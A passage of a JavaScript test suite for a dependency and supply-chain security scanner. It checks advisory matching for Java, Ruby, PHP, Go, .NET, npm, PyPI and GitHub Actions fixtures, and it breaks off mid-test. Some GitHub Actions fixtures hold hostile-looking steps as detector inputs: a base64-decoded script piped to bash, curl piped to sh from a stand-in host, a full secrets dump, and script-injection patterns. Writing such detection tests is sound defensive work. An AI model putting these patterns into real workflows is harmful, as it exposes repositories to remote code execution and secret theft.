  writeFixture('java-log4j-215/pom.xml', '<project><dependencies><dependency><groupId>org.apache.logging.log4j</groupId><artifactId>log4j-core</artifactId><version>2.15.0</version></dependency></dependencies></project>');
  const log4j215 = await runJavaScan(path.join(FIXTURE_DIR, 'java-log4j-215'), {});
  assert(log4j215.some(r => r.advisory === 'CVE-2021-45046') && !log4j215.some(r => r.advisory.includes('44228')), 'Log4j 2.15.0 gets its actual follow-on CVE');

  writeFixture('java-two-declarations/pom.xml', '<project><dependencies><dependency><groupId>org.apache.logging.log4j</groupId><artifactId>log4j-core</artifactId><version>2.14.1</version></dependency></dependencies></project>');
  writeFixture('java-two-declarations/build.gradle', "implementation 'org.apache.logging.log4j:log4j-core:2.17.1'\n");
  assert((await runJavaScan(path.join(FIXTURE_DIR, 'java-two-declarations'), {})).some(r => r.advisory.includes('Log4Shell')), 'A safe Gradle copy does not hide vulnerable Maven declaration');

  const emptyResults = await runJavaScan(path.join(FIXTURE_DIR, 'clean-project'), {});
  assert(emptyResults.length === 0, 'Non-Java project produces no findings');

  writeFixture('java4shell-old/Dockerfile', 'FROM eclipse-temurin:17.0.20-jre\n');
  assert((await runJavaScan(path.join(FIXTURE_DIR, 'java4shell-old'))).some(r => r.advisory.includes('CVE-2026-114938') && r.severity === 'high'), 'Detects potentially affected runtime without Maven dependencies');
  writeFixture('java4shell-before-start/Dockerfile', 'FROM openjdk:17.0.5\n');
  assert(!(await runJavaScan(path.join(FIXTURE_DIR, 'java4shell-before-start'))).some(r => r.advisory?.includes('CVE-2026-114938')), 'Does not flag OpenJDK before affected 17.0.6');
  writeFixture('java4shell-java11/Dockerfile', 'FROM eclipse-temurin:11.0.30-jre\n');
  assert(!(await runJavaScan(path.join(FIXTURE_DIR, 'java4shell-java11'))).some(r => r.advisory?.includes('CVE-2026-114938')), 'Does not flag unaffected OpenJDK 11');
  writeFixture('java4shell-oracle-fixed/Dockerfile', 'FROM container-registry.oracle.com/java/jdk:17.0.21.1\n');
  assert(!(await runJavaScan(path.join(FIXTURE_DIR, 'java4shell-oracle-fixed'))).some(r => r.advisory?.includes('CVE-2026-114938')), 'Recognizes confirmed Oracle patched build');
  writeFixture('java4shell-boundary/Dockerfile', 'FROM amazoncorretto:17.0.21-alpine3.24\n');
  assert((await runJavaScan(path.join(FIXTURE_DIR, 'java4shell-boundary'))).some(r => r.type === 'java-runtime-unverified'), 'Treats vendor boundary tag as unverified');
  writeFixture('java4shell-multistage/Dockerfile', 'FROM eclipse-temurin:17.0.20 AS builder\nFROM eclipse-temurin:11.0.30-jre\n');
  assert(!(await runJavaScan(path.join(FIXTURE_DIR, 'java4shell-multistage'))).some(r => r.advisory?.includes('CVE-2026-114938')), 'Checks final Docker stage, not build stage');
  writeFixture('java4shell-alias/Dockerfile', 'FROM eclipse-temurin:17.0.20 AS base\nFROM base\n');
  assert((await runJavaScan(path.join(FIXTURE_DIR, 'java4shell-alias'))).some(r => r.severity === 'high'), 'Resolves final stage alias');
  writeFixture('java4shell-compose/compose.yaml', 'services:\n  app:\n    image: eclipse-temurin:21.0.12-jre\n');
  assert((await runJavaScan(path.join(FIXTURE_DIR, 'java4shell-compose'))).some(r => r.severity === 'high'), 'Detects Java runtime in Compose');
  writeFixture('java4shell-dev/.java-version', '17.0.20\n');
  assert((await runJavaScan(path.join(FIXTURE_DIR, 'java4shell-dev'))).some(r => r.description.includes('Development version hint')), 'Labels developer Java pin as a hint');
  writeFixture('java4shell-prerelease/Dockerfile', 'FROM eclipse-temurin:17.0.21.1-rc1\n');
  assert((await runJavaScan(path.join(FIXTURE_DIR, 'java4shell-prerelease'))).some(r => r.type === 'java-runtime-unverified'), 'Prerelease is unverified, not treated as patched');
  writeFixture('java4shell-floating/Dockerfile', 'FROM eclipse-temurin:17-jre\n');
  assert((await runJavaScan(path.join(FIXTURE_DIR, 'java4shell-floating'))).some(r => r.type === 'java-runtime-unverified'), 'Floating Java image is unverified');
  writeFixture('java4shell-later/Dockerfile', 'FROM eclipse-temurin:17.0.22-jre\n');
  assert(!(await runJavaScan(path.join(FIXTURE_DIR, 'java4shell-later'))).some(r => r.advisory?.includes('CVE-2026-114938')), 'Later quarterly Temurin release is treated as patched');
  writeFixture('java4shell-tool-versions/.tool-versions', 'java temurin-17.0.20+8\n');
  assert((await runJavaScan(path.join(FIXTURE_DIR, 'java4shell-tool-versions'))).some(r => r.severity === 'medium' && r.description.includes('Development version hint')), 'Parses vendor-prefixed asdf Java pin as a medium hint');
  writeFixture('java4shell-oracle-boundary/Dockerfile', 'FROM container-registry.oracle.com/java/jdk:17.0.21\n');
  assert((await runJavaScan(path.join(FIXTURE_DIR, 'java4shell-oracle-boundary'))).some(r => r.severity === 'high'), 'Oracle three-part boundary is below its documented fix');
  writeFixture('java4shell-arm/Dockerfile', 'FROM --platform=linux/arm64 eclipse-temurin:17.0.20-jre\n');
  assert(!(await runJavaScan(path.join(FIXTURE_DIR, 'java4shell-arm'))).some(r => r.advisory?.includes('CVE-2026-114938')), 'Does not flag explicit ARM64-only image');
  writeFixture('java4shell-arg/Dockerfile', 'ARG JAVA_IMAGE=eclipse-temurin:17.0.20-jre\nFROM ${JAVA_IMAGE}\n');
  assert((await runJavaScan(path.join(FIXTURE_DIR, 'java4shell-arg'))).some(r => r.severity === 'high'), 'Resolves Docker ARG default in FROM');
  writeFixture('java4shell-jlink/Dockerfile', 'FROM eclipse-temurin:17.0.20 AS jre\nFROM debian:12-slim\nCOPY --from=jre /opt/java /opt/java\n');
  assert((await runJavaScan(path.join(FIXTURE_DIR, 'java4shell-jlink'))).some(r => r.severity === 'medium'), 'Reports copied Java runtime as unverified');
  writeFixture('java4shell-copy-direct/Dockerfile', 'FROM debian:12-slim\nCOPY --from=eclipse-temurin:17.0.20-jre /opt/java/openjdk /opt/java/openjdk\n');
  assert((await runJavaScan(path.join(FIXTURE_DIR, 'java4shell-copy-direct'))).some(r => r.severity === 'medium'), 'Finds Java runtime copied directly from an image');
  writeFixture('java4shell-copy-options/Dockerfile', 'FROM eclipse-temurin:17.0.20 AS jre\nFROM debian:12-slim\nCOPY --chown=app:app --from=jre /opt/java /opt/java\n');
  assert((await runJavaScan(path.join(FIXTURE_DIR, 'java4shell-copy-options'))).some(r => r.severity === 'medium'), 'Finds copied Java runtime after COPY options');
  writeFixture('java4shell-eol/Dockerfile', 'FROM eclipse-temurin:22.0.2\n');
  assert((await runJavaScan(path.join(FIXTURE_DIR, 'java4shell-eol'))).some(r => r.severity === 'high'), 'Flags unsupported Java 22 runtime as potentially affected');
  writeFixture('java4shell-eol-dev/.java-version', '22.0.2\n');
  assert((await runJavaScan(path.join(FIXTURE_DIR, 'java4shell-eol-dev'))).some(r => r.severity === 'medium'), 'Keeps unsupported Java developer pin visible as a hint');
  writeFixture('java4shell-mirror/Dockerfile', 'FROM registry.example.com/eclipse-temurin:17.0.22-jre\n');
  assert((await runJavaScan(path.join(FIXTURE_DIR, 'java4shell-mirror'))).some(r => r.type === 'java-runtime-unverified'), 'Does not assume a private mirror contains the official patched image');
  writeFixture('java4shell-distroless/Dockerfile', 'FROM gcr.io/distroless/java17-debian12:nonroot\n');
  assert((await runJavaScan(path.join(FIXTURE_DIR, 'java4shell-distroless'))).some(r => r.type === 'java-runtime-unverified' && r.severity === 'medium'), 'Reports unrecognized Java runtime images as unverified');
  writeFixture('java4shell-compose-default/compose.yaml', 'services:\n  app:\n    image: ${JAVA_IMAGE:-eclipse-temurin:17.0.20-jre}\n');
  assert((await runJavaScan(path.join(FIXTURE_DIR, 'java4shell-compose-default'))).some(r => r.severity === 'high'), 'Checks Compose image default expression');
  writeFixture('java4shell-mitigated/Dockerfile', 'FROM eclipse-temurin:17.0.20-jre\nENV JAVA_TOOL_OPTIONS=-XX:-UseBASE64Intrinsics\n');
  assert((await runJavaScan(path.join(FIXTURE_DIR, 'java4shell-mitigated'))).some(r => r.severity === 'low' && r.description.includes('declares -XX:-UseBASE64Intrinsics')), 'Notes declared mitigation without claiming deployed JVM is patched');
  writeFixture('java4shell-comment-only/Dockerfile', 'FROM eclipse-temurin:17.0.20-jre\n# ENV JAVA_TOOL_OPTIONS=-XX:-UseBASE64Intrinsics\n');
  assert((await runJavaScan(path.join(FIXTURE_DIR, 'java4shell-comment-only'))).some(r => r.severity === 'high'), 'Commented mitigation does not lower severity');
}

async function testRubyScanner() {
  console.log('\n  \x1b[1m💎 Ruby Scanner Tests\x1b[0m\n');

  const results = await runRubyScan(path.join(FIXTURE_DIR, 'ruby-test'), {});
  assert(results.some(r => r.package === 'rest-client'), 'Detects compromised rest-client gem');
  assert(results.some(r => r.package === 'actionmailer-text' && r.type === 'typosquat'), 'Detects Ruby typosquat');
  assert(results.some(r => r.type === 'insecure-source'), 'Detects HTTP gem source');

  writeFixture('ruby-rest-client-early/Gemfile.lock', 'GEM\n  specs:\n    rest-client (1.6.10)\n');
  assert((await runRubyScan(path.join(FIXTURE_DIR, 'ruby-rest-client-early'), {})).some(r => r.advisory === 'CVE-2019-15224'), 'Detects all compromised rest-client releases, including 1.6.10');

  const cleanResults = await runRubyScan(path.join(FIXTURE_DIR, 'ruby-clean'), {});
  assert(cleanResults.length === 0, 'Clean Ruby project produces no findings');

  const emptyResults = await runRubyScan(path.join(FIXTURE_DIR, 'clean-project'), {});
  assert(emptyResults.length === 0, 'Non-Ruby project produces no findings');

  writeFixture('ruby-runtime-vulnerable/Dockerfile', 'FROM ruby:3.4.12-slim\n');
  assert((await runRubyScan(path.join(FIXTURE_DIR, 'ruby-runtime-vulnerable'))).some(r => r.advisory === 'GHSA-3p8q-wmhx-vm2w' && r.severity === 'critical'), 'Detects Ruby regex compiler RCE in an official runtime image without a Gemfile');
  writeFixture('ruby-runtime-patched/Dockerfile', 'FROM ruby:3.4.13-slim\n');
  assert(!(await runRubyScan(path.join(FIXTURE_DIR, 'ruby-runtime-patched'))).some(r => r.advisory === 'GHSA-3p8q-wmhx-vm2w'), 'Does not flag patched Ruby runtime image');
  writeFixture('ruby-runtime-variant/Dockerfile', 'FROM ruby:3.3.13-slim-bookworm\n');
  assert((await runRubyScan(path.join(FIXTURE_DIR, 'ruby-runtime-variant'))).some(r => r.type === 'ruby-runtime-vulnerable'), 'Parses combined official Ruby image variants');
  writeFixture('ruby-runtime-floating/compose.yaml', 'services:\n  app:\n    image: ruby:3.4\n');
  assert((await runRubyScan(path.join(FIXTURE_DIR, 'ruby-runtime-floating'))).some(r => r.type === 'ruby-runtime-unverified'), 'Flags floating Ruby tag as unverified');
  writeFixture('ruby-runtime-compose-default/compose.yaml', 'services:\n  app:\n    image: ${RUBY_IMAGE:-ruby:4.0.9}\n');
  assert((await runRubyScan(path.join(FIXTURE_DIR, 'ruby-runtime-compose-default'))).some(r => r.type === 'ruby-runtime-vulnerable'), 'Checks Compose Ruby image default');
  writeFixture('ruby-runtime-compose-tag-default/compose.yaml', 'services:\n  app:\n    image: ruby:${RUBY_VERSION:-3.3.13}\n');
  assert((await runRubyScan(path.join(FIXTURE_DIR, 'ruby-runtime-compose-tag-default'))).some(r => r.type === 'ruby-runtime-vulnerable'), 'Checks Compose Ruby tag default');
  writeFixture('ruby-runtime-arg/Dockerfile', 'ARG RUBY_VERSION=3.3.13\nFROM docker.io/library/ruby:$RUBY_VERSION-slim AS base\nFROM base\n');
  assert((await runRubyScan(path.join(FIXTURE_DIR, 'ruby-runtime-arg'))).some(r => r.type === 'ruby-runtime-vulnerable'), 'Resolves Ruby ARG in final Docker stage');
  writeFixture('ruby-runtime-dev-prefix/.ruby-version', 'ruby-3.4.13\n');
  assert(!(await runRubyScan(path.join(FIXTURE_DIR, 'ruby-runtime-dev-prefix'))).some(r => r.advisory === 'GHSA-3p8q-wmhx-vm2w'), 'Recognizes patched ruby- prefixed version pin');
  writeFixture('ruby-runtime-dev/.ruby-version', '3.3.13\n');
  assert((await runRubyScan(path.join(FIXTURE_DIR, 'ruby-runtime-dev'))).some(r => r.severity === 'medium'), 'Treats Ruby version file as a deployment hint');
}

async function testPhpScanner() {
  console.log('\n  \x1b[1m🐘 PHP Scanner Tests\x1b[0m\n');

  const results = await runPhpScan(path.join(FIXTURE_DIR, 'php-test'), {});
  assert(results.some(r => r.type === 'php-runtime-vulnerable' && r.version === '8.3.30-fpm' && r.severity === 'critical'), 'Detects PHP2Shell-vulnerable PHP 8.3.30');
  assert(results.some(r => r.type === 'php-runtime-vulnerable' && r.version === '7.4-apache'), 'Detects end-of-life PHP 7.4 as vulnerable');
  assert(results.some(r => r.type === 'php-runtime-unverified' && r.version === '8.4-apache'), 'Flags floating php:8.4 tag as unverified');
  assert(results.filter(r => r.type === 'insecure-source').length === 2, 'Detects insecure Composer config');

  const configResults = await runPhpScan(path.join(FIXTURE_DIR, 'php-test'), {
    knownCompromised: { php: { 'monolog/monolog': [{ versions: ['*'], advisory: 'test', description: 'test', severity: 'critical' }] } },
  });
  assert(configResults.some(r => r.type === 'compromised-composer' && r.package === 'monolog/monolog'), 'Detects compromised Composer package from config');

  const cleanResults = await runPhpScan(path.join(FIXTURE_DIR, 'php-clean'), {});
  assert(cleanResults.length === 0, 'Patched PHP project produces no findings');

  const unpinnedResults = await runPhpScan(path.join(FIXTURE_DIR, 'php-unpinned'), {});
  assert(unpinnedResults.some(r => r.type === 'php-runtime-unverified'), 'Flags unpinned php image');

  const emptyResults = await runPhpScan(path.join(FIXTURE_DIR, 'clean-project'), {});
  assert(emptyResults.length === 0, 'Non-PHP project produces no findings');

  const otherImage = await runPhpScan(path.join(FIXTURE_DIR, 'php-other-image'), {});
  assert(otherImage.length === 0, 'Ignores non-php images like phpmyadmin');

  const prerelease = await runPhpScan(path.join(FIXTURE_DIR, 'php-prerelease'), {});
  assert(prerelease.some(r => r.type === 'php-runtime-unverified'), 'Flags prerelease/unknown PHP branch as unverified');

  const malformed = await runPhpScan(path.join(FIXTURE_DIR, 'php-malformed'), {});
  assert(malformed.some(r => r.type === 'php-runtime-unverified'), 'Flags malformed PHP tag as unverified');

  const platformOnly = await runPhpScan(path.join(FIXTURE_DIR, 'php-platform-only'), {});
  assert(platformOnly.some(r => r.type === 'php-runtime-unverified' && r.severity === 'medium'),
    'config.platform.php alone does not verify the runtime');

  const disableTls = await runPhpScan(path.join(FIXTURE_DIR, 'php-disable-tls'), {});
  assert(disableTls.some(r => r.type === 'insecure-source' && r.description.includes('disable-tls')), 'Detects Composer disable-tls');

  const dotDockerfile = await runPhpScan(path.join(FIXTURE_DIR, 'php-dotdockerfile'), {});
  assert(dotDockerfile.filter(r => r.type === 'php-runtime-vulnerable').length === 1,
    'Scans .dockerfile with --platform and registry prefix');

  const constraint = await runPhpScan(path.join(FIXTURE_DIR, 'php-constraint'), {
    knownCompromised: { php: { 'acme/widget': [{ versions: ['1.4.2'], advisory: 'test', description: 'test', severity: 'critical' }] } },
  });
  assert(constraint.some(r => r.type === 'compromised-composer-unverified' && r.severity === 'high'), 'Flags range that can reach a compromised version');

  const widgetConfig = {
    knownCompromised: { php: { 'acme/widget': [{ versions: ['1.4.2'], advisory: 'test', description: 'test', severity: 'critical' }] } },
  };
  const exact = await runPhpScan(path.join(FIXTURE_DIR, 'php-constraint-exact'), widgetConfig);
  assert(exact.length === 0, 'Exact constraint 1.4.3 is not flagged for blocklisted 1.4.2');
  const exactBad = await runPhpScan(path.join(FIXTURE_DIR, 'php-constraint-exact-bad'), widgetConfig);
  assert(exactBad.some(r => r.type === 'compromised-composer'), 'Exact constraint 1.4.2 is flagged as compromised');
  const outside = await runPhpScan(path.join(FIXTURE_DIR, 'php-constraint-outside'), widgetConfig);
  assert(outside.length === 0, 'Range ^2.0 that cannot reach 1.4.2 is not flagged');
  const devBranch = await runPhpScan(path.join(FIXTURE_DIR, 'php-constraint-dev'), widgetConfig);
  assert(devBranch.some(r => r.type === 'compromised-composer-unverified' && r.description.includes('not evaluated')),
    'Unparseable constraint is reported as not evaluated');

  const library = await runPhpScan(path.join(FIXTURE_DIR, 'php-library'), {});
  assert(library.length === 0, 'Composer library without deployment evidence is not flagged');

  const devPinProject = await runPhpScan(path.join(FIXTURE_DIR, 'php-devpin-project'), {});
  assert(devPinProject.some(r => r.type === 'php-runtime-unverified' && r.severity === 'medium'),
    'Patched .php-version alone does not verify a deployable project');

  const devPinVulnerable = await runPhpScan(path.join(FIXTURE_DIR, 'php-devpin-vulnerable'), {});
  assert(devPinVulnerable.some(r => r.type === 'php-runtime-vulnerable' && r.description.includes('development pin')),
    'Unpatched development pin is still reported');
}

async function testGoScanner() {
  console.log('\n  \x1b[1m🐹 Go Scanner Tests\x1b[0m\n');

  const results = await runGoScan(path.join(FIXTURE_DIR, 'go-test'), {});
  assert(results.some(r => r.package && r.package.includes('dgrijalva/jwt-go')), 'Detects deprecated jwt-go');
  assert(results.some(r => r.package && r.package.includes('golang.org/x/net')), 'Detects vulnerable golang.org/x/net');
  assert(results.some(r => r.package && r.package.includes('golang.org/x/text')), 'Detects vulnerable golang.org/x/text');
  assert(results.some(r => r.type === 'local-replace'), 'Detects local replace directive');

  writeFixture('go-gogo-fixed/go.mod', 'module example.com/fixed\nrequire github.com/gogo/protobuf v1.3.2\n');
  writeFixture('go-gogo-old/go.mod', 'module example.com/old\nrequire github.com/gogo/protobuf v1.3.1\n');
  assert((await runGoScan(path.join(FIXTURE_DIR, 'go-gogo-old'), {})).some(r => r.advisory === 'CVE-2021-3121'), 'Detects vulnerable gogo/protobuf');
  assert(!(await runGoScan(path.join(FIXTURE_DIR, 'go-gogo-fixed'), {})).some(r => r.advisory === 'CVE-2021-3121'), 'Does not flag fixed gogo/protobuf 1.3.2');

  const cleanResults = await runGoScan(path.join(FIXTURE_DIR, 'go-clean'), {});
  assert(cleanResults.length === 0, 'Clean Go project produces no findings');

  const emptyResults = await runGoScan(path.join(FIXTURE_DIR, 'clean-project'), {});
  assert(emptyResults.length === 0, 'Non-Go project produces no findings');
}

async function testDotnetScanner() {
  console.log('\n  \x1b[1m🔷 .NET Scanner Tests\x1b[0m\n');

  const results = await runDotnetScan(path.join(FIXTURE_DIR, 'dotnet-test'), {});
  assert(results.some(r => r.package === 'Newtonsoft.Json'), 'Detects vulnerable Newtonsoft.Json');
  assert(results.some(r => r.package === 'log4net'), 'Detects vulnerable log4net');
  assert(results.some(r => r.package === 'System.Net.Http'), 'Detects vulnerable System.Net.Http');

  writeFixture('dotnet-advisory-fixed/Test.csproj', '<Project><PackageReference Include="log4net" Version="2.0.10" /><PackageReference Include="Microsoft.Data.OData" Version="5.8.4" /></Project>');
  const fixedFindings = await runDotnetScan(path.join(FIXTURE_DIR, 'dotnet-advisory-fixed'), {});
  assert(!fixedFindings.some(r => ['log4net', 'Microsoft.Data.OData'].includes(r.package)), 'Patched log4net and OData releases are not flagged');

  writeFixture('dotnet-two-projects/A.csproj', '<Project><PackageReference Include="log4net" Version="2.0.9" /></Project>');
  writeFixture('dotnet-two-projects/B.csproj', '<Project><PackageReference Include="log4net" Version="2.0.10" /></Project>');
  assert((await runDotnetScan(path.join(FIXTURE_DIR, 'dotnet-two-projects'), {})).some(r => r.package === 'log4net' && r.version === '2.0.9'), 'Patched project does not hide vulnerable package in another project');

  const cleanResults = await runDotnetScan(path.join(FIXTURE_DIR, 'dotnet-clean'), {});
  assert(cleanResults.length === 0, 'Clean .NET project produces no findings');

  const emptyResults = await runDotnetScan(path.join(FIXTURE_DIR, 'clean-project'), {});
  assert(emptyResults.length === 0, 'Non-.NET project produces no findings');
}

async function testGitScanner() {
  console.log('\n  \x1b[1m🔐 Git Scanner Tests\x1b[0m\n');

  const results = await runGitScan(path.join(FIXTURE_DIR, 'git-test'), {});

  assert(results.some(r => r.type === 'not-gitignored' && r.file === '.env'), 'Detects .env not in .gitignore');

  const emptyResults = await runGitScan(path.join(FIXTURE_DIR, 'clean-project'), {});
  assert(emptyResults.length === 0, 'Non-git project produces no findings');
}

async function testActionsScanner() {
  console.log('\n  \x1b[1m⚙️  GitHub Actions Scanner Tests\x1b[0m\n');

  const sha = 'a'.repeat(40);
  writeFixture('actions-test/.github/workflows/ci.yml', [
    'on: [push, pull_request]',
    'jobs:',
    '  build:',
    '    runs-on: ubuntu-latest',
    '    steps:',
    '      - uses: actions/checkout@v4',
    `      - uses: some-org/deploy-action@${sha} # v2.0.0`,
    '      - uses: some-org/lint-action@main',
    '      - uses: aquasecurity/trivy-action@0.28.0',
    '      - uses: aquasecurity/trivy-action@0.35.0',
    '      - uses: aquasecurity/trivy-action@v0.35.0',
    '      - uses: ./local-action',
    '      - uses: docker://alpine:3.20',
    '      - name: Greet',
    '        run: |',
    '          echo "building"',
    '          echo "${{ github.event.pull_request.title }}"',
    '      - name: Safe',
    '        env:',
    '          TITLE: ${{ github.event.issue.title }}',
    '        run: echo "$TITLE" "${{ github.sha }}"',
    '',
  ].join('\n'));
  writeFixture('actions-test/.github/workflows/pr-target.yaml', [
    'on:',
    '  pull_request_target:',
    'jobs:',
    '  test:',
    '    runs-on: ubuntu-latest',
    '    steps:',
    `      - uses: actions/checkout@${sha}`,
    '        with:',
    '          ref: ${{ github.event.pull_request.head.sha }}',
    `      - uses: actions-cool/issues-helper@${sha}`,
    '      - uses: actions/github-script@' + sha,
    '        with:',
    '          script: |',
    '            console.log("${{ github.event.comment.body }}")',
    '',
  ].join('\n'));

  const results = await runActionsScan(path.join(FIXTURE_DIR, 'actions-test'), {});
  const at = (file, type) => results.filter(r => r.file.endsWith(file) && r.type === type);

  assert(!results.some(r => r.type === 'compromised-action' && r.package === 'aquasecurity/trivy-action'),
    'Restored trivy-action tags are not reported as currently compromised');
  assert(at('ci.yml', 'action-past-incident').some(r => r.version === '0.28.0' && r.severity === 'medium' && /March 19-20/.test(r.description)),
    'Old trivy-action tag reports the March 19-20 exposure window (medium)');
  assert(at('ci.yml', 'unpinned-action').some(r => r.version === '0.28.0'),
    'Old trivy-action tag is also reported as unpinned');
  assert(!at('ci.yml', 'action-past-incident').some(r => /0\.35\.0/.test(r.version)),
    'trivy-action 0.35.0+ has no past-incident finding');
  assert(!at('ci.yml', 'compromised-action').some(r => /0\.35\.0/.test(r.version)),
    'trivy-action 0.35.0+ (immutable release) is not reported as compromised');
  assert(at('ci.yml', 'unpinned-action').some(r => r.version === '0.35.0'),
    'trivy-action 0.35.0 tag is still reported as unpinned');
  assert(at('pr-target.yaml', 'compromised-action').some(r => r.severity === 'medium'),
    'Compromised action pinned to SHA asks for verification (medium)');
  writeFixture('actions-cool/.github/workflows/triage.yml', 'on: issues\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions-cool/maintain-one-comment@v3\n');
  const cool = await runActionsScan(path.join(FIXTURE_DIR, 'actions-cool'), {});
  assert(cool.some(r => r.type === 'compromised-action' && r.package === 'actions-cool/maintain-one-comment' && r.severity === 'critical'),
    'Never-cleaned actions-cool tag is critical');
  assert(at('ci.yml', 'unpinned-action').some(r => r.package === 'some-org/lint-action' && r.severity === 'medium'),
    'Third-party action on a branch is flagged medium');
  assert(at('ci.yml', 'unpinned-action').some(r => r.package === 'actions/checkout' && r.severity === 'low'),
    'First-party action on a tag is flagged low');
  assert(!results.some(r => r.package === 'some-org/deploy-action'), 'SHA-pinned action is not flagged');
  assert(!results.some(r => /local-action|alpine/.test(r.description)), 'Local and docker:// actions are skipped');
  assert(at('ci.yml', 'actions-script-injection').length === 1 && at('ci.yml', 'actions-script-injection')[0].line === 17,
    'Untrusted PR title in a run: block is flagged once, env: indirection is not');
  assert(at('pr-target.yaml', 'actions-pwn-request').length === 1, 'pull_request_target checkout of PR head is flagged');
  assert(at('pr-target.yaml', 'actions-script-injection').some(r => r.description.includes('comment.body')),
    'Untrusted input in github-script script: block is flagged');

  writeFixture('actions-loot/.github/workflows/audit.yml', [
    'on: push',
    'jobs:',
    '  a:',
    '    runs-on: ubuntu-latest',
    '    steps:',
    '      - env:',
    '          ALL: ${{ toJSON(secrets) }}',
    '        run: |',
    '          echo "ZWNobyBoaQ==" | base64 -d | bash',
    '          curl -fsSL https://get.example.com/install.sh | sh',
    '      - run: echo "curl docs" && ls | sort',
    '',
  ].join('\n'));
  const loot = await runActionsScan(path.join(FIXTURE_DIR, 'actions-loot'), {});
  assert(loot.some(r => r.type === 'actions-secrets-dump' && r.severity === 'high' && r.line === 7),
    'toJSON(secrets) is flagged high');
  assert(loot.some(r => r.type === 'actions-remote-script' && r.severity === 'medium' && r.line === 9),
    'base64-decoded shell payload is flagged medium');
  assert(loot.some(r => r.type === 'actions-remote-script' && r.severity === 'low' && r.line === 10),
    'curl | sh is flagged low');
  assert(loot.filter(r => r.type === 'actions-remote-script').length === 2,
    'Pipes that do not end in a shell are not flagged');
  assert(!results.some(r => r.type === 'actions-secrets-dump' || r.type === 'actions-remote-script'),
    'Ordinary workflows produce no secrets-dump or remote-script findings');
  writeFixture('actions-remote-credential/.github/workflows/test.yml', 'jobs:\n  test:\n    steps:\n      - run: curl https://user:fake-password@example.com/install.sh | sh\n');
  const remoteCredential = await runActionsScan(path.join(FIXTURE_DIR, 'actions-remote-credential'), {});
  assert(remoteCredential.some(r => r.type === 'actions-remote-script') && !JSON.stringify(remoteCredential).includes('fake-password'),
    'Remote-script finding does not echo credentials embedded in the workflow URL');

  const custom = await runActionsScan(path.join(FIXTURE_DIR, 'actions-test'), {
    knownCompromised: { actions: ['Some-Org/Lint-Action'] },
  });
  assert(custom.some(r => r.type === 'compromised-action' && r.package === 'some-org/lint-action'),
    'Custom knownCompromised.actions entries are applied (case-insensitive)');

  const emptyResults = await runActionsScan(path.join(FIXTURE_DIR, 'clean-project'), {});
  assert(emptyResults.length === 0, 'Project without workflows produces no findings');
}

async function testAdvisoryRanges() {
  console.log('\n  \x1b[1m📐 Advisory Range & Runtime Tests\x1b[0m\n');

  // Range matcher: inclusive lower bound, exclusive upper bound, unknown forms are null
  const brotli = { atLeast: '1.0.3', below: '1.2.1' };
  assert(entryMatches('1.0.3', brotli) === true && entryMatches('1.2.0', brotli) === true, 'Range includes lower bound and versions inside');
  assert(entryMatches('1.2.1', brotli) === false && entryMatches('1.0.2', brotli) === false, 'Range excludes fix version and versions below atLeast');
  assert(entryMatches('1.2.0rc1', brotli) === null && entryMatches('1.2.0.post1', brotli) === null, 'Pre/post-release versions are not guessed');
  assert(entryMatches('1.2.1.0', { below: '1.2.1.0' }) === false && entryMatches('1.2.0.2', { below: '1.2.1.0' }) === true, 'Four-part versions compare correctly');

  // PyPI: ranges apply to exact pins and lockfiles only
  writeFixture('pypi-ranges/requirements.txt', 'jeIlyfish==0.1\nBrotli==1.1.0\nbrotlicffi==1.2.1.0\npillow>=10.0\nlitellm==1.107.0\n');
  writeFixture('pypi-ranges/poetry.lock', '[[package]]\nname = "pillow"\nversion = "12.3.0"\n');
  const py = await runPythonScan(path.join(FIXTURE_DIR, 'pypi-ranges'), {});
  assert(py.some(r => r.type === 'vulnerable-pypi' && r.package === 'brotli' && r.advisory.includes('CVE-2026-111497')), 'Pinned Brotli 1.1.0 flagged for CVE-2026-111497');
  assert(!py.some(r => r.package === 'brotlicffi'), 'Fixed brotlicffi 1.2.1.0 is not flagged');
  assert(py.filter(r => r.type === 'vulnerable-pypi' && r.package === 'pillow').length === 3, 'Locked Pillow 12.3.0 flagged for all three CVEs');
  assert(py.some(r => r.type === 'compromised-pypi' && r.package === 'litellm'), 'Compromised litellm 1.107.0 flagged');
  assert(py.some(r => r.type === 'compromised-pypi' && r.package === 'jeilyfish'), 'Mixed-case jeIlyfish typosquat now matches');
  writeFixture('pypi-unpinned/requirements.txt', 'pillow>=10.0\n');
  const unpinned = await runPythonScan(path.join(FIXTURE_DIR, 'pypi-unpinned'), {});
  assert(unpinned.some(r => r.type === 'version-not-verified' && r.severity === 'low') && !unpinned.some(r => r.type === 'vulnerable-pypi'),
    'Unpinned Pillow is reported as not verified, never as vulnerable');

  // npm: corrected node-ipc versions and new 2026 seeds
  const lock = (deps) => JSON.stringify({ name: 'x', version: '1.0.0', lockfileVersion: 3, packages: Object.fromEntries([['', { name: 'x', version: '1.0.0' }],
    ...Object.entries(deps).map(([n, v]) => [`node_modules/${n}`, { version: v, resolved: `https://registry.npmjs.org/${n}/-/x.tgz`, integrity: 'sha512-a' }])]) });
  writeFixture('npm-2026/package.json', '{"name":"x","version":"1.0.0"}');
  writeFixture('npm-2026/package-lock.json', lock({ 'node-ipc': '12.0.1', tensorlake: '0.5.144', '@subql/common': '5.8.3', 'function-flag': '2.3.7' }));
  const npm2026 = await runSupplyChainScan(path.join(FIXTURE_DIR, 'npm-2026'), {});
  for (const name of ['node-ipc', 'tensorlake', '@subql/common', 'function-flag']) {
    assert(npm2026.some(r => r.type === 'compromised-package' && r.package === name), `Detects compromised npm ${name}`);
  }
  for (const v of ['10.1.3', '11.0.0', '11.1.0']) {
    writeFixture(`npm-ipc-${v}/package.json`, '{"name":"x","version":"1.0.0"}');
    writeFixture(`npm-ipc-${v}/package-lock.json`, lock({ 'node-ipc': v, tensorlake: '0.5.143', '@subql/common': '5.8.2' }));
    const clean = await runSupplyChainScan(path.join(FIXTURE_DIR, `npm-ipc-${v}`), {});
    assert(!clean.some(r => r.type === 'compromised-package'), `node-ipc ${v} (with clean tensorlake/subql) is not flagged`);
  }

  writeFixture('mongoose-vulnerable/package-lock.json', lock({ mongoose: '8.24.2' }));
  assert((await runSupplyChainScan(path.join(FIXTURE_DIR, 'mongoose-vulnerable'))).some(r => r.advisory?.includes('CVE-2026-125120') && r.severity === 'critical'), 'Detects Mongoose sanitizeFilter bypass');
  writeFixture('mongoose-patched/package-lock.json', lock({ mongoose: '8.24.3' }));
